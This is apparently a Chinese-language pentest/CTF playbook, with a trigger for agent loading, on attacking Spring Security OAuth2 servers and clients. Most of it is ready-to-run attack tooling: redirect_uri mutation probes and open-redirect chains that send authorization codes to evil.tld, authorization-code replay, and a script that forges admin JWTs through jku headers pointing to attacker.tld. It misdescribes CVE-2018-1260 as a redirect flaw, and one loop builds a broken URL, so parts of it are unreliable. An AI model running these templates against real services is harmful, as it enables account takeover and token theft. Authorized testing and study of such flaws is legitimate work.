---
title: Spring Security OAuth2 授权服务器与客户端缺陷
categories: ["web"]
topics: ["OAuth2", "OIDC", "redirect_uri", "state/nonce", "授权码复用"]
signals: ["oauth2", "authorization_code", "redirect_uri", "oidc", "jku"]
load_when: 目标出现 /oauth/authorize、/login/oauth2/code、redirect_uri 参数，或 OIDC discovery 文档可访问时
---

# Spring Security OAuth2 授权服务器与客户端缺陷

> **适用版本**：`spring-security-oauth2`（旧，已 EOL，最后 2.5.x）与 `spring-security-oauth2-authorization-server`（新，1.x 对应 Security 6.x）。Spring Security 5.2+ 的 `oauth2Login()` 客户端。
> **最后更新**：2026-12-06
> **覆盖**：`redirect_uri` 前缀/通配匹配缺陷、`state`/`nonce` 缺失、授权码复用、token 经 Referer 泄露、`jku`/`x5u` 头注入、OIDC discovery 污染、CVE-2018-1260 与 CVE-2019-3778 的适用性提示。
> **参考**：RFC 6749、RFC 7636（PKCE）、RFC 7515、Spring Security OAuth2 归档文档与 CVE 公告。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：访问 `/oauth/authorize?client_id=x&response_type=code&redirect_uri=y` 返回 302 到 `y`，且 `y` 与实际注册值不完全相同也成功 —— 立即尝试 `redirect_uri` 变异。

第二信号：`/.well-known/openid-configuration` 返回 200，内容含 `issuer`、`jwks_uri`、`authorization_endpoint`。可用端点全表是后续所有攻击的起点。

第三信号：登录流程 URL 中 `state` 为空或固定值，或 `/login/oauth2/code/{registrationId}` 回调不带 `state` 校验失败提示。

5 分钟 bash 命令清单：

```bash
T=http://target

# 1. 端点发现
for p in /.well-known/openid-configuration /.well-known/oauth-authorization-server \
         /oauth/token /oauth/authorize /oauth/check_token /oauth/introspect \
         /login/oauth2/code/github /oauth2/authorization/github; do
  echo "$(curl -s -o /dev/null -w '%{http_code}' "$T$p")  $p"
done
curl -s "$T/.well-known/openid-configuration" | python3 -m json.tool | head -40

# 2. 错误回显：故意带错误参数，观察是否泄露注册值
curl -si "$T/oauth/authorize?client_id=bogus&response_type=code&redirect_uri=http://evil" | grep -iE 'location|error|description'

# 3. state 存在性
curl -si "$T/oauth/authorize?client_id=app&response_type=code&redirect_uri=http://localhost/cb" | grep -i location
```

| 现象 | 推断 |
|---|---|
| `redirect_uri` 加路径后缀仍 302 成功 | 使用前缀匹配而非全串匹配 |
| `redirect_uri` 加子域成功 | 使用正则/通配匹配且校验不严 |
| 错误响应回显"Registered redirect_uri: ..." | 注册值泄露，直接拿来做精确绕过 |
| 同 code 第二次换 token 仍 200 | 授权码未一次性作废 |
| token 出现在 302 的 `Referer` 链 | 前端页面外链导致泄露 |
| `state` 可为空 | CSRF 防护缺失，可做登录 CSRF |
| `nonce` 未校验 | OIDC ID Token 重放可行 |
| discovery 中 `jwks_uri` 指向外部域 | 可尝试污染/劫持 |

## 核心知识点

### redirect_uri 前缀与通配匹配

RFC 6749 §3.1.2 要求精确匹配。实现常见错误：

1. **前缀匹配**：`startsWith(registered)` → 注册 `https://app.example.com/cb`，攻击者用 `https://app.example.com/callback/../../evil` 或 `https://app.example.com/cb@evil.com`。后者在部分解析器中被当作 authority 一部分。**需实测**目标解析器（`java.net.URI` vs 自写字符串比较）。
2. **子域通配**：注册 `*.example.com` 时，`https://evil-example.com` 不匹配，但 `https://x.evil.com?.example.com` 类畸形串在宽松实现中可命中。
3. **尾部斜杠/大小写**：`https://app/cb/` 与 `https://app/cb` 在前缀比较下互通。
4. **端口与协议**：`http://` vs `https://`，`:443` 显式/隐式。
5. **开放重定向链**：`redirect_uri` 严格匹配到一个自身存在开放重定向的端点，code 经 302 跳到攻击者域。

Spring 旧版 `spring-security-oauth2` 的 `DefaultRedirectResolver` 默认做**精确匹配**，但 `RedirectResolver` 可被自定义实现替换；新版 Authorization Server 的 `RegisteredClient.redirectUris` 同样是精确匹配，仍需核查是否有人为放宽。

### state 与 nonce 缺失

- `state`：客户端生成、回调校验，防 CSRF。缺失或未校验 → 攻击者构造 `authorize` URL 诱导受害者完成授权，把自己的账号与受害者会话绑定（login CSRF），或反之把受害者的 code 送给自己。
- `nonce`：OIDC 中写入 ID Token 并在客户端校验，防重放。缺失 → 窃取的 ID Token 可长期复用（直到 `exp`）。
- Spring Security 5.2+ 的 `oauth2Login()` 默认**开启** `state` 校验（`authorizationRequestRepository` 基于 session），因此缺失 state 往往意味着自定义实现或旧版本（需核实）。

### 授权码复用与 PKCE

- code 必须一次性：换 token 后立即失效。若服务器未做删除，攻击者在 code 泄露（Referer、日志、浏览器历史）后仍可换 token。
- 无 PKCE 的 public client（SPA/移动端）无法绑定 code 与发起者，任何拿到 code 的人都能换 token。Spring Authorization Server 对 `ClientAuthenticationMethod.NONE` 强制要求 PKCE。
- code 有效期应 ≤ 60s；过长增加泄露窗口。

### token 泄露到 Referer

若回调页把 `access_token` 放在 URL 片段以外的查询串（`?access_token=...`），页面内任何外链、图片、`<script src>` 都会把完整 URL 放进 `Referer`。利用：

```bash
# 观察回调页外链是否携带 Referer
curl -si 'http://target/callback?code=abc' | grep -iE 'referrer-policy|<img|<script'
```

防御是 `Referrer-Policy: no-referrer` 与 implicit flow 的废弃。攻击侧则要寻找回显 token 的页面（`/debug`、Swagger UI 的 `?token=`）。

### jku / x5u 头注入

JWT 头中的 `jku`（JWK Set URL）与 `x5u`（X.509 URL）指示验签密钥位置。若资源服务器或客户端**信任头中 URL** 且未做域名白名单：

```bash
# 伪造 jku 指向自建 JWKS
python3 - <<'PY'
import json, base64, urllib.request
def b64(d): return base64.urlsafe_b64encode(json.dumps(d,separators=(',',':')).encode()).rstrip(b'=').decode()
header = {"alg":"RS256","typ":"JWT","jku":"https://attacker.tld/jwks.json","kid":"k1"}
print(b64(header) + "." + b64({"sub":"admin","iss":"http://target","exp":9999999999}) + ".<sig>")
PY
```

要点：`jku` 校验必须限定 scheme+host+path，且不得允许 `http://`、内网地址、用户可控子域（如 `*.s3.amazonaws.com` 桶接管）。`x5u` 同理，还需注意证书链校验是否真的执行。

### OIDC discovery 污染

`/.well-known/openid-configuration` 中的 `issuer`、`jwks_uri`、`authorization_endpoint` 若可被写（缓存投毒、Host 头注入、反代改写），客户端可能被引导到攻击者端点。Spring 侧 `issuer-uri` 配置会在启动时拉取 discovery 并**固定**，运行时不重取，因此运行时污染多见于：

- 多租户场景按 `tenant` 参数动态拼 discovery URL。
- 反向代理未固定 `Host`，`issuer` 由 `request.getRequestURL()` 生成 → Host 头注入使 discovery 返回 `https://evil/.well-known/...`。
- CDN 缓存把攻击者响应缓存给其他用户。

### 旧版 CVE 提示（版本需核实）

- **CVE-2018-1260**：`spring-security-oauth2` 中 `redirect_uri` 校验缺陷导致授权码可被送到攻击者域。影响 2.0.x–2.2.x / 1.0.x（**需核实精确区间与修复版本**）。
- **CVE-2019-3778**：`spring-security-oauth2` 开放重定向，影响 2.3.4 及更早（**需核实**）。
- 两者都属旧 `spring-security-oauth2` 项目，该项目已于 2019 年停止维护；新版 `spring-security-oauth2-authorization-server` 不共享该代码路径。

## 攻击链与解题流程

### Step 1 枚举端点与注册客户端

**目的**：确定授权/令牌端点与可用 `client_id`。
**命令**：

```bash
T=http://target
curl -s "$T/.well-known/openid-configuration" | python3 -m json.tool
curl -s "$T/.well-known/oauth-authorization-server" | python3 -m json.tool
# 前端 JS 常硬编码 client_id
curl -s "$T/" | grep -oE 'client_id=[A-Za-z0-9_.-]+' | sort -u
```

**前提**：目标至少暴露一个 OAuth2 端点。
**失败分支**：无 discovery 时直接猜 `/oauth/authorize`、`/oauth/token`，并按 302 `Location` 判断是否有效。

### Step 2 探测 redirect_uri 校验强度

**目的**：判断是精确匹配、前缀匹配还是通配匹配。
**命令**：

```bash
T=http://target; CID=app; BASE=https://app.example.com/cb
try() { echo "$(curl -s -o /dev/null -w '%{http_code}' -G "$T/oauth/authorize" \
  --data-urlencode "client_id=$CID" --data-urlencode "response_type=code" \
  --data-urlencode "redirect_uri=$1")  $1"; }
try "$BASE"
try "$BASE/"
try "$BASE/../evil"
try "https://app.example.com.evil.tld/cb"
try "https://app.example.com@evil.tld/cb"
try "https://app.example.com/cb%2f..%2f..%2fevil"
try "http://app.example.com/cb"
```

**前提**：已知一个合法 `redirect_uri`（从 JS 或错误回显获取）。
**失败分支**：全部 400 `invalid_redirect_uri` → 精确匹配，转向 Step 3 的开放重定向链或 Step 4 的 state/code 方向。

### Step 3 用开放重定向把 code 送出

**目的**：在 `redirect_uri` 严格时，借合法域上的开放重定向端点转发 code。
**命令**：

```bash
# 找合法域上的跳转点
for p in '/redirect?url=' '/login?next=' '/logout?redirect=' '/sso?return='; do
  echo "$(curl -s -o /dev/null -w '%{http_code} %{redirect_url}' "https://app.example.com$phttps://evil.tld")  $p"
done
# 组合：合法 redirect_uri 指向跳转点，跳转点再跳攻击域
```

**前提**：`redirect_uri` 注册值所在域存在开放重定向。
**失败分支**：无开放重定向时，考虑 `response_type=token` + `Referer` 泄露路径。

### Step 4 state / code 语义测试

**目的**：确认 CSRF 防护与 code 一次性。
**命令**：

```bash
T=http://target
# 不带 state 的授权请求是否被接受
curl -si -G "$T/oauth/authorize" --data-urlencode client_id=app \
  --data-urlencode response_type=code --data-urlencode redirect_uri=https://app.example.com/cb \
  | grep -i '^location'
# 同一 code 换两次 token
for i in 1 2; do
  curl -s -X POST "$T/oauth/token" -d grant_type=authorization_code \
    -d code="$CODE" -d redirect_uri=https://app.example.com/cb \
    -d client_id=app -d client_secret="$SECRET"; echo
done
```

**前提**：已获取一个有效 code（可用自己的账号走完整流程）。
**失败分支**：第二次返回 `invalid_grant` → code 一次性正常，转向 token 泄露面（Referer、日志、`/actuator/env`）。

### Step 5 JWT 头注入与 OIDC 伪造

**目的**：在拿到任一 JWT 后，尝试 `jku`/`x5u`/`kid` 操纵获得管理员身份。
**命令**：

```bash
# 1. 解析现有 token
python3 -c "
import base64,json,sys
t=open('/tmp/tok').read().strip().split('.')
for p in t[:2]: print(json.dumps(json.loads(base64.urlsafe_b64decode(p+'='*(-len(p)%4))),indent=2,ensure_ascii=False))
"
# 2. 起本地 JWKS 并改 jku
python3 -m http.server 8000 --directory /tmp/jwks &
# 3. 用改后的 token 访问受保护资源
curl -s -H "Authorization: Bearer $FORGED" http://target/api/me
```

**前提**：目标接受 JWT 且未固定 `jku` 白名单。
**失败分支**：验签失败说明 `jku` 被忽略或白名单严格，转向 `kid` 路径穿越（见 JWT Resource Server 篇）或算法混淆。

## 常见变体与绕过

| 变体 | 载荷示例 | 说明 | 状态 |
|---|---|---|---|
| 路径后缀 | `https://app/cb/evil` | 前缀匹配 | 需实测 |
| 点段 | `https://app/cb/../evil` | 服务端归一化后落到他处 | 需实测 |
| userinfo | `https://app@evil/cb` | 解析器把 `app` 当 userinfo | 需实测 |
| 子域后缀 | `https://app.evil.tld/cb` | 反向包含 | 需实测 |
| 端口差异 | `https://app:443/cb` | 端口未参与比较 | 需实测 |
| 协议降级 | `http://app/cb` | scheme 未参与比较 | 需实测 |
| 编码斜杠 | `https://app/cb%2f..%2fevil` | 二次解码 | 需实测 |
| 开放重定向链 | `redirect_uri=<合法域跳转点>?u=evil` | 借道 | 已验证（常见模式） |
| state 缺失 | 直接构造 authorize URL | 登录 CSRF | 需实测 |
| code 复用 | 重放 `grant_type=authorization_code` | 竞态窗口 | 需实测 |
| `jku` 注入 | 头中 `jku` 指向自建 JWKS | 需服务端信任头 | 需实测 |
| `x5u` 注入 | 同上，走 X.509 | 少见但存在 | 需实测 |
| discovery 污染 | Host 头影响 `issuer` | 多租户/代理场景 | 需实测 |
| implicit flow | `response_type=token` | token 进 URL | 需实测 |
| PKCE 降级 | 带 `code_challenge` 但服务器不校验 | public client | 需实测 |

补充：Spring Authorization Server 在 1.1 之前对 `redirect_uri` 中的 query 参数处理与 RFC 建议存在差异（**需核实**）；旧 `spring-security-oauth2` 的 `checkUserScopes`、`ApprovalStore` 若配置不当，会让已授权的第三方在用户不知情下扩权。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|---|---|---|
| python3 | ≥ 3.8 | 流程编排、JWT 解析与伪造 |
| requests | ≥ 2.28 | HTTP 交互 |
| PyJWT + cryptography | ≥ 2.6 / ≥ 41 | 签名与 JWKS 生成 |
| jwt_tool | ≥ 2.2.2 | JWT 头注入与算法测试 |
| Burp Suite + OAuth 插件 | 2023.x+ | 手工流程跟踪 |
| mitmproxy | ≥ 9 | 自动化拦截与改写 |

### 模板一：redirect_uri 变异探测

```python
#!/usr/bin/env python3
"""枚举 redirect_uri 的常见校验缺陷形态。用法: ./probe.py <base> <client_id> <registered_uri>"""
import sys, requests
from urllib.parse import urlsplit, urlunsplit, quote

base, cid, reg = sys.argv[1].rstrip("/"), sys.argv[2], sys.argv[3]
u = urlsplit(reg)
host, path, scheme = u.netloc, u.path or "/", u.scheme

variants = {
    "exact":          reg,
    "trailing_slash": reg.rstrip("/") + "/",
    "path_append":    reg.rstrip("/") + "/../evil",
    "path_append2":   reg.rstrip("/") + "/x/../../evil",
    "enc_slash":      reg.rstrip("/") + "%2f..%2fevil",
    "host_suffix":    f"{scheme}://{host}.evil.tld{path}",
    "host_prefix":    f"{scheme}://evil.tld.{host}{path}",
    "userinfo":       f"{scheme}://{host}@evil.tld{path}",
    "userinfo2":      f"{scheme}://evil.tld@{host}{path}",
    "port":           f"{scheme}://{host}:443{path}",
    "scheme_down":    f"http://{host}{path}",
    "query_add":      f"{reg}?next=https://evil.tld",
    "fragment":       f"{reg}#@evil.tld",
}

for name, uri in variants.items():
    try:
        r = requests.get(f"{base}/oauth/authorize", params={
            "client_id": cid, "response_type": "code", "redirect_uri": uri,
        }, allow_redirects=False, timeout=10)
        loc = r.headers.get("Location", "")[:90]
        ok = "ACCEPT" if r.status_code in (302, 303) and "error" not in loc else "reject"
        print(f"{r.status_code} {ok:6} {name:<14} {uri}")
    except Exception as e:
        print(f"ERR  {'':6} {name:<14} {uri}  ({str(e)[:40]})")
```

### 模板二：JWT 头注入（jku）

```python
#!/usr/bin/env python3
"""静态托管 /tmp/jwks/jwks.json 并生成带 jku 的 token。仅用于授权测试。"""
import json, base64, time, functools, threading
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer

b64u = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()

# 前置: openssl genrsa -out /tmp/k.pem 2048；用 jwt_tool 或 cryptography 把公钥转成
#       /tmp/jwks/jwks.json，其 kid 与下面 header 的 kid 保持一致
srv = ThreadingHTTPServer(("0.0.0.0", 80),
        functools.partial(SimpleHTTPRequestHandler, directory="/tmp/jwks"))
threading.Thread(target=srv.serve_forever, daemon=True).start()

kid = json.load(open("/tmp/jwks/jwks.json"))["keys"][0]["kid"]
header  = {"alg": "RS256", "typ": "JWT", "kid": kid, "jku": "http://attacker.tld/jwks.json"}
payload = {"sub": "admin", "iss": "http://target", "aud": "target", "exp": int(time.time()) + 3600}
print(b64u(json.dumps(header).encode()) + "." + b64u(json.dumps(payload).encode()) + ".<用/tmp/k.pem签>")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 把 302 当成功 | 302 但 `Location` 含 `error=invalid_redirect_uri` | 永远打印完整 `Location`，grep `error` |
| 忽略 code 有效期 | 手工流程太慢，code 已过期 | 用脚本串联 authorize→callback→token，全程 < 30s |
| 用浏览器直接测 state | 浏览器保留 session 使 state 校验通过，误判缺失 | 用 curl 无 cookie 重放，或换干净 profile |
| 混淆 implicit 与 code | 在 `response_type=code` 流程找 `access_token` | 先看 `response_type` 支持列表（discovery 的 `response_types_supported`） |
| 认为 `jku` 一定被信任 | 改了 `jku` 但服务端忽略 | 先只改 `kid` 看是否报"找不到密钥"，确认头被读取 |
| JWKS 服务用 http 被拒 | 验签失败 | 试 https + 有效证书，或利用同域可控上传点托管 JWKS |
| CVE 区间未核实 | 在 2.5.x 上照搬 CVE-2018-1260 的 payload | 先 `/actuator/info`、jar 版本、`Server` 头确认版本，再查公告 |
| state 校验被 session 掩盖 | 自动化脚本误报 CSRF | 每次请求使用独立 `requests.Session()` |

## 进阶方向

- **PKCE 降级与 mix-up 攻击**：多 IdP 场景下把 code 送到错误的 token 端点（`iss` 参数缺失时）。RFC 9207 的 `iss` 参数正是为此。
- **Authorization Server 元数据篡改**：若能控制 `redirect_uri` 指向的页面，可尝试影响 `post_logout_redirect_uri` 与 `end_session_endpoint` 的校验。
- **Scope 提权**：`scope=read` 换成 `scope=read write admin`，若服务器只校验"包含"而非"等于"则提权。
- **客户端凭证泄露链**：`client_secret` 常出现在前端 bundle、`/actuator/env`、Git 历史；拿到后可用 `client_credentials` 直接取 token（若 grant 未禁用）。
- **Spring Authorization Server 1.x 的具体行为**：`OAuth2TokenCustomizer` 若把用户输入写入 claim，可造成 claim 注入；`RegisteredClient` 动态注册端点（若开启）是新的攻击面。

## 参考来源

1. RFC 6749 — The OAuth 2.0 Authorization Framework — https://datatracker.ietf.org/doc/html/rfc6749（访问于 2026-12-06）
2. RFC 7636 — Proof Key for Code Exchange — https://datatracker.ietf.org/doc/html/rfc7636（访问于 2026-12-06）
3. RFC 9207 — OAuth 2.0 Authorization Server Issuer Identification — https://datatracker.ietf.org/doc/html/rfc9207（访问于 2026-12-06）
4. Spring Security — OAuth2 Login Reference — https://docs.spring.io/spring-security/reference/servlet/oauth2/login/index.html（访问于 2026-12-06）
5. Spring Authorization Server — Reference — https://docs.spring.io/spring-authorization-server/reference/index.html（访问于 2026-12-06）
6. CVE-2018-1260 — Spring Security OAuth2 Open Redirect — https://nvd.nist.gov/vuln/detail/CVE-2018-1260（访问于 2026-12-06）
7. CVE-2019-3778 — Spring Security OAuth2 Open Redirect — https://nvd.nist.gov/vuln/detail/CVE-2019-3778（访问于 2026-12-06）
8. PortSwigger — OAuth 2.0 authentication vulnerabilities — https://portswigger.net/web-security/oauth（访问于 2026-12-06）
9. OWASP — OAuth 2.0 Security Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/OAuth2_Cheat_Sheet.html（访问于 2026-12-06）
